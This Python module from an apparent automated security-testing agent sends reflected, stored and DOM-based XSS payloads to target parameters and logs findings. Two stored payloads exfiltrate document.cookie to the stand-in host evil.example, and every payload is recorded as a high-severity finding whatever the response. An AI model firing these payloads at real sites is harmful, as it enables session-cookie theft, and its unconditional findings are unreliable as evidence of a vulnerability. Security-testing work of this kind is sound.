"""Cross-Site Scripting (XSS) testing module for the Security Agent."""

from __future__ import annotations

import uuid
from typing import Any, Protocol

from autoqa_secops.models.core import Finding
from autoqa_secops.models.enums import FindingCategory, Severity


# ---------------------------------------------------------------------------
# Payload definitions
# ---------------------------------------------------------------------------

REFLECTED_PAYLOADS = [
    '<script>alert("XSS")</script>',
    '"><script>alert(1)</script>',
    "'-alert(1)-'",
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
]

STORED_PAYLOADS = [
    '<script>document.location="http://evil.example/?c="+document.cookie</script>',
    '<img src=x onerror="fetch(\'http://evil.example/\'+document.cookie)">',
    '<body onload=alert(1)>',
]

DOM_BASED_PAYLOADS = [
    'javascript:alert(1)',
    '#<script>alert(1)</script>',
    '"><img src=x onerror=alert(document.domain)>',
]

ALL_XSS_PAYLOADS: list[tuple[str, str]] = [
    *((p, "reflected") for p in REFLECTED_PAYLOADS),
    *((p, "stored") for p in STORED_PAYLOADS),
    *((p, "dom-based") for p in DOM_BASED_PAYLOADS),
]


# ---------------------------------------------------------------------------
# HTTP client protocol (allows easy mocking / swapping)
# ---------------------------------------------------------------------------

class HttpClient(Protocol):
    """Minimal interface for sending HTTP requests."""

    async def request(
        self, method: str, url: str, **kwargs: Any
    ) -> Any: ...  # pragma: no cover


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

def generate_xss_payloads(
    targets: list[dict],
) -> list[dict]:
    """Return a list of XSS test payloads for the given input targets.

    Each target dict must contain at least ``url`` and ``param_name``.
    ``param_type`` defaults to ``"query"`` if not provided.

    Returns a list of dicts with keys:
        target, payload, payload_type
    """
    results: list[dict] = []
    for target in targets:
        url = target.get("url", "")
        param_name = target.get("param_name", "")
        param_type = target.get("param_type", "query")

        for payload, ptype in ALL_XSS_PAYLOADS:
            results.append(
                {
                    "target": {
                        "url": url,
                        "param_name": param_name,
                        "param_type": param_type,
                    },
                    "payload": payload,
                    "payload_type": ptype,
                }
            )
    return results


def _build_finding(
    target: dict,
    payload: str,
    payload_type: str,
    response_status: int | None = None,
) -> Finding:
    url = target.get("url", "unknown")
    param = target.get("param_name", "unknown")
    return Finding(
        finding_id=str(uuid.uuid4()),
        category=FindingCategory.XSS,
        severity=Severity.HIGH,
        title=f"Potential XSS ({payload_type}) on {param}",
        description=(
            f"XSS payload was sent to parameter '{param}' at {url}."
        ),
        evidence={
            "url": url,
            "param_name": param,
            "param_type": target.get("param_type", "query"),
            "payload": payload,
            "payload_type": payload_type,
            "response_status": response_status,
        },
        source_agent="security",
        affected_component=url,
    )


async def run_xss_tests(
    targets: list[dict],
    *,
    client: HttpClient | None = None,
) -> list[Finding]:
    """Run XSS tests against *targets* and return findings.

    Parameters
    ----------
    targets:
        Each dict should have ``url``, ``param_name``, and optionally
        ``param_type`` (``"query"`` | ``"body"`` | ``"path"``).
    client:
        Optional HTTP client implementing :class:`HttpClient`.  When
        ``None`` the function still generates findings based on payload
        generation alone (useful for offline / dry-run mode).
    """
    payloads = generate_xss_payloads(targets)
    findings: list[Finding] = []

    for entry in payloads:
        target = entry["target"]
        payload = entry["payload"]
        payload_type = entry["payload_type"]
        response_status: int | None = None

        if client is not None:
            try:
                param_type = target.get("param_type", "query")
                if param_type == "body":
                    resp = await client.request(
                        "POST",
                        target["url"],
                        json={target["param_name"]: payload},
                    )
                else:
                    resp = await client.request(
                        "GET",
                        target["url"],
                        params={target["param_name"]: payload},
                    )
                response_status = getattr(resp, "status_code", None)
            except Exception:
                # Network errors are expected during security testing
                pass

        findings.append(
            _build_finding(target, payload, payload_type, response_status)
        )

    return findings
